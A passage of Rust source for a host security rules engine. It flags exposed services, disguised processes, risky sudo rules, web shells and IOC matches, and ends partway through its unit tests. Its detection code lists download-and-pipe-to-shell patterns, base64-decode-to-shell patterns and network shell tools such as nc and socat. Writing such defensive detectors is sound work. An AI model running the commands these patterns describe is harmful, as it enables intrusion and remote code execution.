//! The rules: facts of one host + its approved baseline + settings + IOCs →
//! findings. Pure and deterministic; the app calls it after each read.

use std::collections::BTreeMap;

use super::baseline::{self, Baseline, Diff, Item};
use super::ioc::{Ioc, IocKind};
use super::profiles::Rule;
use super::*;
use crate::model::HostReport;

/// Everything the rules look at for one host.
#[derive(Debug, Clone, Copy)]
pub struct Input<'a> {
    pub report: Option<&'a HostReport>,
    pub integrity: Option<&'a Integrity>,
    pub appscan: Option<&'a AppScan>,
    pub baseline: &'a Baseline,
    pub settings: &'a Settings,
    pub iocs: &'a [Ioc],
    pub rules: &'a [Rule],
    /// The host is marked as a mail sender (#237).
    pub mail_sender: bool,
    /// Profiles turned off for this host (#240).
    pub profiles_off: &'a [String],
    /// Mail queue counts of the previous rounds, oldest first (#235).
    pub mailq_history: &'a [u32],
    /// Rounds in a row each busy process key was busy (#237, see [`cpu_keys`]).
    pub cpu_streak: &'a BTreeMap<String, u32>,
    /// This computer's clock, used when the host gave none.
    pub now: i64,
}

/// Every finding of the host, worst first.
pub fn evaluate(i: &Input) -> Vec<Finding> {
    let mut f = Vec::new();
    let live = i.report.and_then(|r| r.sec_live.as_ref());
    let slow = i.report.and_then(|r| r.sec_slow.as_ref());
    let host_now = slow
        .and_then(|s| s.meta.now)
        .or_else(|| live.and_then(|l| l.meta.now))
        .unwrap_or(i.now);
    if let Some(r) = i.report {
        exposed(&mut f, r, i.settings);
    }
    if let Some(l) = live {
        mail_queue(&mut f, l, i);
        processes(&mut f, l, i);
        connections(&mut f, l, i, slow);
    }
    if let Some(s) = slow {
        audits(&mut f, s, i.settings, host_now);
        helper_state(&mut f, s);
        startup(&mut f, s);
        keys(&mut f, s);
        hardening(&mut f, s, i.settings);
        app_eol(&mut f, s, i.profiles_off, host_now);
    }
    if let Some(l) = live
        && l.meta.helper == "norule"
    {
        f.push(Finding::new(
            "helper",
            Severity::Warn,
            "norule",
            "The security read helper is installed but its sudo rule is missing",
        ));
    }
    baseline_findings(&mut f, i, slow, live);
    read_access(&mut f, live.map(|l| (&l.meta, &l.noaccess)), "live");
    read_access(&mut f, slow.map(|s| (&s.meta, &s.noaccess)), "slow");
    if let Some(x) = i.integrity {
        integrity(&mut f, x);
        read_access(&mut f, Some((&x.meta, &x.noaccess)), "integrity");
    }
    if let Some(a) = i.appscan {
        appscan(&mut f, a, i, slow);
        read_access(&mut f, Some((&a.meta, &a.noaccess)), "appscan");
    }
    iocs(&mut f, i, live, slow);
    f.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.check.cmp(&b.check))
            .then_with(|| a.key.cmp(&b.key))
    });
    f.dedup_by(|a, b| a.check == b.check && a.key == b.key);
    f
}

/// Not loopback, private, link-local, CGNAT or documentation-free local
/// ranges: an address on the internet.
pub fn public_ip(ip: &str) -> bool {
    use std::net::IpAddr;
    match ip.parse::<IpAddr>() {
        Ok(IpAddr::V4(a)) => {
            let o = a.octets();
            !(a.is_loopback()
                || a.is_private()
                || a.is_link_local()
                || a.is_unspecified()
                || a.is_broadcast()
                || (o[0] == 100 && (64..128).contains(&o[1])))
        }
        Ok(IpAddr::V6(a)) => {
            let s = a.segments();
            !(a.is_loopback()
                || a.is_unspecified()
                || (s[0] & 0xfe00) == 0xfc00
                || (s[0] & 0xffc0) == 0xfe80)
        }
        Err(_) => false,
    }
}

fn all_interfaces(a: &str) -> bool {
    matches!(a, "0.0.0.0" | "*" | "::" | "" | "0:0:0:0:0:0:0:0")
}

// ------------------------------------------------------------------ #235

fn exposed(f: &mut Vec<Finding>, r: &HostReport, s: &Settings) {
    let name = |p: u16| {
        s.sensitive_ports
            .iter()
            .find(|(x, _)| *x == p)
            .map(|(_, n)| n)
    };
    for l in &r.listeners {
        if l.proto != "tcp" && l.port != 11211 {
            continue;
        }
        if let Some(n) = name(l.port)
            && all_interfaces(&l.address)
        {
            let who = if l.process.is_empty() {
                String::new()
            } else {
                format!(" ({})", l.process)
            };
            f.push(Finding::new(
                "exposed_service",
                Severity::Warn,
                format!("port|{}", l.port),
                format!("{n} port {} listens on all interfaces{who}", l.port),
            ));
        }
    }
    for c in &r.docker.containers {
        for p in &c.published {
            if let Some(n) = name(p.host_port).or_else(|| name(p.container_port))
                && all_interfaces(&p.host_ip)
            {
                f.push(Finding::new(
                    "exposed_service",
                    Severity::Warn,
                    format!("port|{}", p.host_port),
                    format!(
                        "{n} of container {} published on port {} of all interfaces",
                        c.name, p.host_port
                    ),
                ));
            }
        }
    }
}

fn mail_queue(f: &mut Vec<Finding>, l: &LiveSec, i: &Input) {
    let Some(q) = &l.mailq else { return };
    let s = i.settings;
    let top: Vec<String> = q
        .senders
        .iter()
        .take(5)
        .map(|(w, n)| format!("{n} from {w}"))
        .collect();
    let mut h: Vec<u32> = i.mailq_history.to_vec();
    h.push(q.count);
    let growing = h.len() >= 4 && h.windows(2).rev().take(3).all(|w| w[1] > w[0]);
    let sev = if q.count >= s.mailq_fail {
        Severity::Fail
    } else if q.count >= s.mailq_warn || (growing && q.count > 0) {
        Severity::Warn
    } else {
        return;
    };
    let grow = if growing {
        ", growing three rounds in a row"
    } else {
        ""
    };
    f.push(
        Finding::new(
            "mail_queue",
            sev,
            "queue",
            format!("{} messages in the {} queue{grow}", q.count, q.tool),
        )
        .evidence(top),
    );
}

fn audits(f: &mut Vec<Finding>, s: &SlowSec, set: &Settings, now: i64) {
    for a in &s.audits {
        let sev = match a.status.as_str() {
            "fail" => Severity::Fail,
            "warn" => Severity::Warn,
            _ => Severity::Ok,
        };
        let what = match a.lynis {
            Some((idx, w, sug)) => format!(
                "Lynis: hardening index {}, {w} warnings, {sug} suggestions",
                idx.map_or("?".into(), |x| x.to_string())
            ),
            None => format!("{}: {}", a.name, sev.title()),
        };
        f.push(Finding::new("audit_result", sev, a.path.clone(), what).evidence(a.lines.clone()));
        let max = i64::from(set.audit_max_age_hours) * 3600;
        if let Some(t) = a.time
            && now - t > max
        {
            f.push(Finding::new(
                "audit_stale",
                Severity::Warn,
                a.path.clone(),
                format!(
                    "{} was last written {} ago (more than {} h): the job stopped?",
                    a.name,
                    crate::strategy::human_secs((now - t).clamp(0, u32::MAX as i64) as u32),
                    set.audit_max_age_hours
                ),
            ));
        }
    }
}

fn read_access(f: &mut Vec<Finding>, x: Option<(&Meta, &Vec<String>)>, tier: &str) {
    let Some((m, na)) = x else { return };
    if na.is_empty() {
        return;
    }
    f.push(
        Finding::new(
            "read_access",
            Severity::NeedsAccess,
            tier,
            format!(
                "{} check{} could not read {} place{} as {}",
                tier,
                if tier == "slow" || tier == "live" {
                    "s"
                } else {
                    ""
                },
                na.len(),
                if na.len() == 1 { "" } else { "s" },
                if m.user.is_empty() {
                    "the login user"
                } else {
                    &m.user
                }
            ),
        )
        .evidence(na.iter().take(40).cloned()),
    );
}

// ------------------------------------------------------------------ #236

fn helper_state(f: &mut Vec<Finding>, s: &SlowSec) {
    if s.meta.via != "helper" {
        return;
    }
    for p in super::helper::problems(&s.meta) {
        f.push(Finding::new("helper", p.0, p.1, p.2));
    }
}

// ------------------------------------------------------------------ #237

fn suspicious_line(l: &str) -> bool {
    let lower = l.to_ascii_lowercase();
    let temp = ["/tmp/", "/var/tmp/", "/dev/shm/"]
        .iter()
        .any(|t| lower.contains(t));
    let hidden = lower
        .split(|c: char| c.is_whitespace() || c == '"' || c == '\'' || c == '=')
        .any(|w| {
            w.starts_with('/') && w.contains("/.") && !w.contains("/./") && !w.contains("/../")
        });
    let download = (lower.contains("curl ") || lower.contains("wget ") || lower.contains("fetch "))
        && [
            "| sh",
            "|sh",
            "| bash",
            "|bash",
            "| /bin/sh",
            "| /bin/bash",
            "-o- ",
            "-qo-",
        ]
        .iter()
        .any(|p| lower.contains(p));
    let decode = lower.contains("base64 -d")
        && (lower.contains("| sh") || lower.contains("| bash") || lower.contains("|sh"));
    temp || hidden || download || decode
}

fn startup(f: &mut Vec<Finding>, s: &SlowSec) {
    for e in s
        .startup
        .iter()
        .filter(|e| e.is_line() && e.kind != "dotfile")
    {
        if suspicious_line(&e.line) {
            f.push(
                Finding::new(
                    "startup_suspicious",
                    Severity::Fail,
                    format!("{}|{}", e.path, e.line),
                    format!(
                        "{} runs something from a temporary or hidden place, or a download",
                        e.path
                    ),
                )
                .evidence([e.line.clone()]),
            );
        }
    }
    for e in s
        .startup
        .iter()
        .filter(|e| e.is_line() && e.kind == "dotfile")
    {
        if suspicious_line(&e.line) {
            f.push(
                Finding::new(
                    "startup_suspicious",
                    Severity::Fail,
                    format!("{}|{}", e.path, e.line),
                    format!(
                        "Login script {} starts something from a temporary or hidden place",
                        e.path
                    ),
                )
                .evidence([e.line.clone()]),
            );
        }
    }
}

fn keys(f: &mut Vec<Finding>, s: &SlowSec) {
    for k in s.keys.iter().filter(|k| !k.login_shell()) {
        f.push(Finding::new(
            "ssh_key_nologin",
            Severity::Warn,
            format!("{}|{}", k.user, k.fingerprint),
            format!(
                "Account {} ({}) has an SSH key {} {}",
                k.user,
                if k.shell.is_empty() {
                    "no shell"
                } else {
                    &k.shell
                },
                k.kind,
                k.comment
            ),
        ));
    }
}

/// Keys of busy processes this round (for the app's CPU streaks).
pub fn cpu_keys(l: &LiveSec, pct: u32) -> Vec<String> {
    l.procs
        .iter()
        .filter(|p| p.cpu.is_some_and(|c| c >= pct as f32))
        .map(proc_key)
        .collect()
}

fn proc_key(p: &Proc) -> String {
    let what = if p.exe.is_empty() {
        p.args.split_whitespace().next().unwrap_or("")
    } else {
        &p.exe
    };
    format!("{}|{what}", p.user)
}

/// Hidden folders that well-known tools install themselves into.
const HIDDEN_OK: &[&str] = &[
    "/.local/",
    "/.vscode-server/",
    "/.cursor-server/",
    "/.nvm/",
    "/.cargo/",
    "/.rustup/",
    "/.pyenv/",
    "/.sdkman/",
    "/.bun/",
    "/.deno/",
    "/.volta/",
    "/.rbenv/",
    "/.asdf/",
    "/.jenkins/",
    "/.m2/",
    "/.gradle/",
    "/.npm/",
    "/.dotnet/",
];

fn processes(f: &mut Vec<Finding>, l: &LiveSec, i: &Input) {
    for p in &l.procs {
        let who = format!("pid {} ({}): {}", p.pid, p.user, p.args);
        let key = proc_key(p);
        match p.why.as_str() {
            "deleted" => f.push(Finding::new(
                "proc_deleted",
                Severity::Fail,
                key,
                format!("Runs {} — {who}", p.exe),
            )),
            "temp" => f.push(Finding::new(
                "proc_temp",
                Severity::Fail,
                key,
                format!("Runs {} — {who}", p.exe),
            )),
            "hidden" if !HIDDEN_OK.iter().any(|h| p.exe.contains(h)) => f.push(Finding::new(
                "proc_temp",
                Severity::Fail,
                key,
                format!("Runs {} from a hidden folder — {who}", p.exe),
            )),
            "kthread-title" | "kthread-name" => f.push(Finding::new(
                "proc_disguised",
                Severity::Fail,
                key,
                format!("Looks like a kernel thread but runs {} — {who}", p.exe),
            )),
            // `/bin/sh` → dash, `python3` → python3.12: links to the same program.
            "title" if same_family(p.args.split_whitespace().next().unwrap_or(""), &p.exe) => {}
            "title" => {
                let a0 = p.args.split_whitespace().next().unwrap_or("");
                let system = ["/usr/sbin/", "/usr/bin/", "/sbin/", "/bin/", "/usr/lib/"]
                    .iter()
                    .any(|d| a0.starts_with(d));
                f.push(Finding::new(
                    "proc_disguised",
                    if system {
                        Severity::Fail
                    } else {
                        Severity::Warn
                    },
                    key,
                    format!("Calls itself {a0} but runs {} — {who}", p.exe),
                ));
            }
            _ => {}
        }
        if let Some(c) = p.cpu
            && c >= i.settings.cpu_busy_pct as f32
            && i.cpu_streak.get(&proc_key(p)).copied().unwrap_or(0) >= i.settings.cpu_busy_rounds
        {
            f.push(Finding::new(
                "proc_cpu",
                Severity::Warn,
                proc_key(p),
                format!(
                    "{c:.0} % CPU for {}+ rounds — {who}",
                    i.settings.cpu_busy_rounds
                ),
            ));
        }
    }
}

/// A program name and the program it runs belong to one interpreter family
/// (distributions link `/bin/sh` to dash or bash, `python3` to `python3.12`).
fn same_family(a0: &str, exe: &str) -> bool {
    fn family(p: &str) -> String {
        let b = p.rsplit('/').next().unwrap_or(p);
        let b = b.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
        match b {
            "sh" | "dash" | "bash" | "ash" | "busybox" | "ksh" | "mksh" | "zsh" => "sh".into(),
            "nodejs" => "node".into(),
            other => other.to_string(),
        }
    }
    !a0.is_empty() && family(a0) == family(exe)
}

const INTERPRETERS: &[&str] = &[
    "sh", "bash", "dash", "ash", "zsh", "ksh", "csh", "tcsh", "perl", "ruby", "php", "lua", "nc",
    "ncat", "netcat", "socat", "telnet",
];

fn interpreter(p: &str) -> bool {
    let p = p.trim();
    INTERPRETERS.contains(&p)
        || p.starts_with("python")
        || (p.starts_with("php") && p[3..].chars().all(|c| c.is_ascii_digit() || c == '.'))
}

fn connections(f: &mut Vec<Finding>, l: &LiveSec, i: &Input, slow: Option<&SlowSec>) {
    let mail_host = i.mail_sender
        || slow.is_some_and(|s| {
            s.apps
                .iter()
                .any(|a| ["postfix", "exim", "mailsuite"].contains(&a.profile.as_str()))
        })
        || i.report
            .is_some_and(|r| r.listeners.iter().any(|x| x.port == 25 && x.proto == "tcp"));
    for c in l
        .conns
        .iter()
        .filter(|c| c.outbound && public_ip(&c.remote_ip))
    {
        let what = format!(
            "{} (pid {}) → {}:{}",
            if c.process.is_empty() {
                "?"
            } else {
                &c.process
            },
            c.pid.map_or("?".into(), |p| p.to_string()),
            c.remote_ip,
            c.remote_port
        );
        if interpreter(&c.process) {
            f.push(Finding::new(
                "conn_interpreter",
                Severity::Fail,
                format!("{}|{}|{}", c.process, c.remote_ip, c.remote_port),
                what.clone(),
            ));
        }
        if [25, 465, 587].contains(&c.remote_port) && !mail_host {
            f.push(Finding::new(
                "conn_smtp",
                Severity::Fail,
                format!("smtp|{}", c.process),
                what,
            ));
        }
    }
}

fn hardening(f: &mut Vec<Finding>, s: &SlowSec, set: &Settings) {
    for (m, o) in &s.mounts {
        let opts: Vec<&str> = o.split(',').collect();
        if o == "-" {
            f.push(Finding::new(
                "mount_noexec",
                Severity::Warn,
                m.clone(),
                format!("{m} is not a separate mount, so it cannot have noexec"),
            ));
        } else if !opts.contains(&"noexec") {
            f.push(Finding::new(
                "mount_noexec",
                Severity::Warn,
                m.clone(),
                format!("{m} is mounted without noexec ({o})"),
            ));
        }
    }
    for (file, rule) in risky_sudo(&s.sudo, &set.risky_sudo) {
        f.push(
            Finding::new(
                "sudo_risky",
                Severity::Warn,
                format!("{file}|{rule}"),
                format!("{file}: {rule}"),
            )
            .evidence([rule.clone()]),
        );
    }
    for (p, why) in &s.writable {
        f.push(Finding::new(
            "writable_exec",
            Severity::Fail,
            p.clone(),
            format!("Root runs {p}: {why}"),
        ));
    }
    for w in &s.firewall {
        if !w.running.is_empty() && !w.saved.is_empty() && w.running != w.saved {
            f.push(Finding::new(
                "firewall_drift",
                Severity::Warn,
                format!("{}|{}", w.kind, w.file),
                format!(
                    "{} rules in memory differ from {} (lost on reboot)",
                    w.kind, w.file
                ),
            ));
        }
    }
}

/// Passwordless sudo rules that allow ALL, a wildcard or a program with a
/// shell / file-read escape. Telepad's own helper rule is not one of them.
pub fn risky_sudo(lines: &[(String, String)], risky: &[String]) -> Vec<(String, String)> {
    let mut aliases: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for (_, l) in lines {
        if let Some(def) = l.trim().strip_prefix("Cmnd_Alias") {
            for part in def.split(':') {
                if let Some((name, cmds)) = part.split_once('=') {
                    aliases.insert(
                        name.trim().to_string(),
                        cmds.split(',').map(|c| c.trim().to_string()).collect(),
                    );
                }
            }
        }
    }
    let mut out = Vec::new();
    for (file, l) in lines {
        let l = l.trim();
        if l.starts_with("Cmnd_Alias") || l.starts_with("Defaults") {
            continue;
        }
        let Some((_, cmds)) = l.split_once("NOPASSWD:") else {
            continue;
        };
        let mut list: Vec<String> = Vec::new();
        for c in cmds.split(',') {
            let c = c.trim().trim_start_matches("NOPASSWD:").trim();
            let c = c
                .strip_prefix("PASSWD:")
                .map(str::trim)
                .unwrap_or(c)
                .to_string();
            match aliases.get(&c) {
                Some(more) => list.extend(more.iter().cloned()),
                None => list.push(c),
            }
        }
        let bad = list.iter().any(|c| {
            if c.starts_with(super::helper::HELPER_PATH) {
                return false;
            }
            let prog = c.split_whitespace().next().unwrap_or("");
            let base = prog.rsplit('/').next().unwrap_or(prog);
            c == "ALL"
                || prog.contains('*')
                || risky.iter().any(|r| r == base)
                || (base.starts_with("python") && risky.iter().any(|r| r == "python"))
        });
        if bad {
            out.push((file.clone(), l.to_string()));
        }
    }
    out
}

fn integrity(f: &mut Vec<Finding>, x: &Integrity) {
    if x.tool.is_empty() && x.noaccess.is_empty() {
        f.push(Finding::new(
            "integrity",
            Severity::Info,
            "tool",
            "No package checker (rpm, debsums, dpkg --verify) on this host",
        ));
    }
    for c in &x.changed {
        let path = c.split_whitespace().last().unwrap_or(c);
        f.push(
            Finding::new(
                "integrity",
                Severity::Fail,
                path.to_string(),
                format!("{path} differs from its package"),
            )
            .evidence([c.clone()]),
        );
    }
}

/// New / changed items against the baseline. A kind with no approved item
/// yet asks for "Approve all" once instead of listing everything.
fn baseline_findings(
    f: &mut Vec<Finding>,
    i: &Input,
    slow: Option<&SlowSec>,
    live: Option<&LiveSec>,
) {
    let all = baseline::items(slow, live, i.appscan);
    let pending = unapproved_kinds(i.baseline, &all);
    if !pending.is_empty() {
        let n = all
            .iter()
            .filter(|it| pending.contains(&kind_group(it.kind())))
            .count();
        f.push(Finding::new(
            "startup_new",
            Severity::Info,
            "baseline",
            format!(
                "Not approved yet: {n} item{} ({}) — Approve all to make this the approved state",
                if n == 1 { "" } else { "s" },
                pending.join(", ")
            ),
        ));
    }
    let entries: BTreeMap<String, &baseline::Entry> = slow
        .map(|s| s.startup.iter().map(|e| (e.item().key, e)).collect())
        .unwrap_or_default();
    let keys: BTreeMap<String, &AccountKey> = slow
        .map(|s| {
            s.keys
                .iter()
                .map(|k| (baseline::key_item(k).key, k))
                .collect()
        })
        .unwrap_or_default();
    for it in &all {
        if pending.contains(&kind_group(it.kind())) {
            continue;
        }
        let d = i.baseline.diff(it);
        if d == Diff::Same {
            continue;
        }
        let changed = d == Diff::Changed;
        let mut finding = match it.kind() {
            "file" | "line" => {
                let Some(e) = entries.get(&it.key) else {
                    continue;
                };
                let what = if e.is_line() {
                    format!("New line in {}: {}", e.path, e.line)
                } else if changed {
                    format!("Changed {} file {}", e.kind, e.path)
                } else {
                    format!("New {} file {}", e.kind, e.path)
                };
                Finding::new("startup_new", Severity::Fail, it.key.clone(), what)
            }
            "key" => {
                let Some(k) = keys.get(&it.key) else { continue };
                Finding::new(
                    "ssh_key_new",
                    Severity::Fail,
                    it.key.clone(),
                    format!(
                        "New key for {}: {} {} {} ({})",
                        k.user, k.kind, k.fingerprint, k.comment, k.path
                    ),
                )
            }
            "dest" => {
                let mut p = it.key.splitn(3, '|').skip(1);
                let (prog, port) = (p.next().unwrap_or(""), p.next().unwrap_or(""));
                let ips: Vec<String> = live
                    .map(|l| {
                        l.conns
                            .iter()
                            .filter(|c| c.outbound && baseline::dest_item(c).key == it.key)
                            .map(|c| format!("{}:{}", c.remote_ip, c.remote_port))
                            .collect()
                    })
                    .unwrap_or_default();
                Finding::new(
                    "conn_new",
                    Severity::Warn,
                    it.key.clone(),
                    format!("{prog} connects to port {port} (not approved before)"),
                )
                .evidence(ips)
            }
            "web" => Finding::new(
                "app_recent_script",
                Severity::Warn,
                it.key.clone(),
                format!(
                    "{} script {}",
                    if changed { "Changed" } else { "New" },
                    it.key.trim_start_matches("web|")
                ),
            ),
            _ => continue,
        };
        finding.approve = Some(it.clone());
        f.push(finding);
    }
}

/// What one "Approve all" group covers: startup (files and lines), keys,
/// destinations, web root scripts.
pub fn kind_group(kind: &str) -> &'static str {
    match kind {
        "file" | "line" => "startup entries",
        "key" => "SSH keys",
        "dest" => "outbound destinations",
        "web" => "web root scripts",
        "page" => "web pages",
        _ => "other",
    }
}

/// Groups present in `all` with nothing approved in the baseline yet.
pub fn unapproved_kinds(b: &Baseline, all: &[Item]) -> Vec<&'static str> {
    let mut v: Vec<&'static str> = all
        .iter()
        .map(|it| kind_group(it.kind()))
        .filter(|g| {
            !b.items
                .keys()
                .any(|k| kind_group(k.split('|').next().unwrap_or("")) == *g)
                && !b.items.contains_key(&format!("init|{g}"))
        })
        .collect();
    v.sort_unstable();
    v.dedup();
    v
}

/// Items "Approve all" writes: every item plus a marker per group, so a
/// group that is empty today still counts as approved.
pub fn approve_all_items(all: &[Item]) -> Vec<Item> {
    let mut v = all.to_vec();
    let mut groups: Vec<&str> = all.iter().map(|i| kind_group(i.kind())).collect();
    groups.sort_unstable();
    groups.dedup();
    v.extend(
        groups
            .into_iter()
            .map(|g| Item::new(format!("init|{g}"), "")),
    );
    v
}

// ------------------------------------------------------------------ #238

fn iocs(f: &mut Vec<Finding>, i: &Input, live: Option<&LiveSec>, slow: Option<&SlowSec>) {
    let active: Vec<&Ioc> = i
        .iocs
        .iter()
        .filter(|x| x.expires.is_none_or(|e| e > i.now))
        .collect();
    if active.is_empty() {
        return;
    }
    let mut hit = |ioc: &Ioc, where_: String| {
        f.push(
            Finding::new(
                "ioc_match",
                Severity::Fail,
                format!("{}|{}", ioc.kind.as_str(), ioc.value),
                format!("{} {} seen: {where_}", ioc.kind.title(), ioc.value),
            )
            .evidence(if ioc.note.is_empty() {
                vec![]
            } else {
                vec![ioc.note.clone()]
            }),
        );
    };
    for ioc in &active {
        match ioc.kind {
            IocKind::Ip | IocKind::Cidr => {
                for c in live.map(|l| l.conns.as_slice()).unwrap_or(&[]) {
                    if ioc.matches_ip(&c.remote_ip) {
                        hit(
                            ioc,
                            format!(
                                "connection {} ↔ {}:{}",
                                c.process, c.remote_ip, c.remote_port
                            ),
                        );
                    }
                }
            }
            IocKind::Proc => {
                for p in live.map(|l| l.procs.as_slice()).unwrap_or(&[]) {
                    if p.args.contains(&ioc.value) || p.exe.contains(&ioc.value) {
                        hit(ioc, format!("process {} {}", p.pid, p.args));
                    }
                }
                for c in live.map(|l| l.conns.as_slice()).unwrap_or(&[]) {
                    if c.process == ioc.value {
                        hit(
                            ioc,
                            format!("connection of {} to {}", c.process, c.remote_ip),
                        );
                    }
                }
            }
            IocKind::Path | IocKind::Name | IocKind::Text | IocKind::Domain => {
                for e in slow.map(|s| s.startup.as_slice()).unwrap_or(&[]) {
                    let text = format!("{} {}", e.path, e.line);
                    if ioc.matches_text(&text) {
                        hit(ioc, format!("startup entry {} {}", e.path, e.line));
                    }
                }
                for p in live.map(|l| l.procs.as_slice()).unwrap_or(&[]) {
                    if ioc.matches_text(&format!("{} {}", p.exe, p.args)) {
                        hit(ioc, format!("process {} {}", p.pid, p.args));
                    }
                }
                if let Some(r) = i.report {
                    for c in &r.docker.containers {
                        if ioc.matches_text(&format!("{} {}", c.name, c.image)) {
                            hit(ioc, format!("container {} ({})", c.name, c.image));
                        }
                    }
                }
            }
            IocKind::Sha256 => {
                for e in slow.map(|s| s.startup.as_slice()).unwrap_or(&[]) {
                    if e.sha.eq_ignore_ascii_case(&ioc.value) {
                        hit(ioc, format!("startup file {}", e.path));
                    }
                }
                for w in i.appscan.map(|a| a.shells.as_slice()).unwrap_or(&[]) {
                    if w.sha.eq_ignore_ascii_case(&ioc.value) {
                        hit(ioc, format!("web root file {}", w.path));
                    }
                }
            }
        }
    }
}

// ------------------------------------------------------------------ #240

fn profile_on(off: &[String], p: &str) -> bool {
    !off.iter().any(|o| o == p)
}

fn app_eol(f: &mut Vec<Finding>, s: &SlowSec, off: &[String], now: i64) {
    let today = crate::history::format_utc(now);
    let today = today.get(..10).unwrap_or("");
    for a in s.apps.iter().filter(|a| profile_on(off, &a.profile)) {
        let Some(end) = crate::eol::app_end_of_support(&a.profile, &a.version) else {
            continue;
        };
        match crate::eol::support(end, today) {
            Some(crate::eol::Support::Ended { days_ago }) => f.push(Finding::new(
                "app_eol",
                Severity::Fail,
                format!("{}|{}", a.profile, a.version),
                format!(
                    "{} {} out of support since {end} ({days_ago} days)",
                    a.profile, a.version
                ),
            )),
            Some(crate::eol::Support::EndingSoon { days_left }) => f.push(Finding::new(
                "app_eol",
                Severity::Warn,
                format!("{}|{}", a.profile, a.version),
                format!(
                    "{} {} support ends on {end} (in {days_left} days)",
                    a.profile, a.version
                ),
            )),
            _ => {}
        }
    }
}

fn appscan(f: &mut Vec<Finding>, a: &AppScan, i: &Input, slow: Option<&SlowSec>) {
    let off = i.profiles_off;
    if profile_on(off, "webroot") {
        for w in &a.shells {
            f.push(
                Finding::new(
                    "app_webshell",
                    Severity::Fail,
                    w.path.clone(),
                    format!("{} contains {}", w.path, w.pattern),
                )
                .evidence([format!("sha256 {}", w.sha)]),
            );
        }
        for w in &a.dumps {
            f.push(Finding::new(
                "app_public_secret",
                Severity::Fail,
                w.path.clone(),
                format!("{} is inside a web root", w.path),
            ));
        }
    }
    if profile_on(off, "services") {
        for p in a.pids.iter().filter(|p| !p.alive) {
            f.push(Finding::new(
                "app_pid_stale",
                Severity::Warn,
                p.path.clone(),
                format!("{} names pid {}, which is not running", p.path, p.pid),
            ));
        }
    }
    if profile_on(off, "cron") {
        for (file, line) in &a.cron_block {
            f.push(
                Finding::new(
                    "app_cron_block",
                    Severity::Fail,
                    format!("{file}|{line}"),
                    format!("{file}: entry outside the managed block"),
                )
                .evidence([line.clone()]),
            );
        }
    }
    let apps = slow.map(|s| s.apps.as_slice()).unwrap_or(&[]);
    for (rule, outcome) in super::profiles::outcomes(i.rules, &a.rules, apps, off) {
        let worst = if rule.severity == "fail" {
            Severity::Fail
        } else {
            Severity::Warn
        };
        let (sev, what) = match outcome {
            super::profiles::Outcome::Active(file) => {
                (worst, format!("{}: active in {file}", rule.title))
            }
            super::profiles::Outcome::RunningOnly(file) => (
                Severity::Warn,
                format!(
                    "{}: fixed in the file but not in the running copy {file}",
                    rule.title
                ),
            ),
            super::profiles::Outcome::Template(file) => (
                Severity::Warn,
                format!(
                    "{}: template {file} would restore it on regeneration or upgrade",
                    rule.title
                ),
            ),
        };
        f.push(
            Finding::new("app_rule", sev, format!("{}|{}", rule.id, what), what)
                .evidence([format!("Reference: {}", rule.reference)]),
        );
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{Listener, PortMap};

    fn input<'a>(r: &'a HostReport, b: &'a Baseline, s: &'a Settings) -> Input<'a> {
        static EMPTY: BTreeMap<String, u32> = BTreeMap::new();
        Input {
            report: Some(r),
            integrity: None,
            appscan: None,
            baseline: b,
            settings: s,
            iocs: &[],
            rules: &[],
            mail_sender: false,
            profiles_off: &[],
            mailq_history: &[],
            cpu_streak: &EMPTY,
            now: 1_797_200_000,
        }
    }

    fn report(live: &str, slow: &str) -> HostReport {
        let mut r = HostReport::default();
        let rs = parse::runs(&format!("{live}\n{slow}"));
        for run in rs {
            match run.meta.mode.as_str() {
                "live" => r.sec_live = Some(parse::live(&run)),
                "slow" => r.sec_slow = Some(parse::slow(&run)),
                _ => {}
            }
        }
        r
    }

    fn fixture(name: &str) -> String {
        std::fs::read_to_string(format!(
            "{}/tests/fixtures/security/{name}",
            env!("CARGO_MANIFEST_DIR")
        ))
        .unwrap()
    }

    fn checks(f: &[Finding]) -> Vec<(&str, Severity)> {
        f.iter().map(|x| (x.check.as_str(), x.severity)).collect()
    }

    #[test]
    fn exposed_services_from_listeners_and_containers() {
        let mut r = HostReport {
            listeners: vec![
                Listener {
                    proto: "tcp".into(),
                    address: "0.0.0.0".into(),
                    port: 6379,
                    process: "redis-server".into(),
                },
                Listener {
                    proto: "tcp".into(),
                    address: "127.0.0.1".into(),
                    port: 3306,
                    process: String::new(),
                },
                Listener {
                    proto: "tcp".into(),
                    address: "::".into(),
                    port: 22,
                    process: String::new(),
                },
            ],
            ..Default::default()
        };
        r.docker.containers = vec![crate::model::Container {
            name: "cache".into(),
            published: vec![PortMap {
                host_ip: "0.0.0.0".into(),
                host_port: 21211,
                container_port: 11211,
                proto: "tcp".into(),
            }],
            ..Default::default()
        }];
        let (b, s) = (Baseline::default(), Settings::default());
        let f = evaluate(&input(&r, &b, &s));
        let exp: Vec<&Finding> = f.iter().filter(|x| x.check == "exposed_service").collect();
        assert_eq!(exp.len(), 2);
        assert!(
            exp.iter()
                .any(|x| x.detail.contains("Redis port 6379") && x.detail.contains("redis-server"))
        );
        assert!(exp.iter().any(|x| x.detail.contains("container cache")));
    }

    #[test]
    fn live_fixture_flags_processes_connections_and_queue() {
        let r = report(&fixture("live.txt"), "");
        let (b, s) = (Baseline::default(), Settings::default());
        let f = evaluate(&input(&r, &b, &s));
        let c = checks(&f);
        assert!(c.contains(&("proc_deleted", Severity::Fail)));
        assert!(c.contains(&("proc_disguised", Severity::Fail)), "{c:?}");
        assert!(c.contains(&("proc_temp", Severity::Fail)));
        assert!(c.contains(&("conn_interpreter", Severity::Fail)));
        assert!(c.contains(&("conn_smtp", Severity::Fail)));
        assert!(c.contains(&("mail_queue", Severity::Warn)));
        // vscode-server in a hidden folder is fine.
        assert!(!f.iter().any(|x| x.detail.contains(".vscode-server")));
        // Nothing approved yet: one prompt, no "new destination" flood.
        assert!(
            f.iter()
                .any(|x| x.check == "startup_new" && x.key == "baseline")
        );
        assert!(!f.iter().any(|x| x.check == "conn_new"));
    }

    #[test]
    fn a_mail_host_may_send_mail() {
        let r = report(&fixture("live.txt"), "");
        let (b, s) = (Baseline::default(), Settings::default());
        let mut i = input(&r, &b, &s);
        i.mail_sender = true;
        assert!(!evaluate(&i).iter().any(|x| x.check == "conn_smtp"));
    }

    #[test]
    fn queue_growth_and_thresholds() {
        let r = report(&fixture("live.txt"), "");
        let (b, s) = (
            Baseline::default(),
            Settings {
                mailq_warn: 1000,
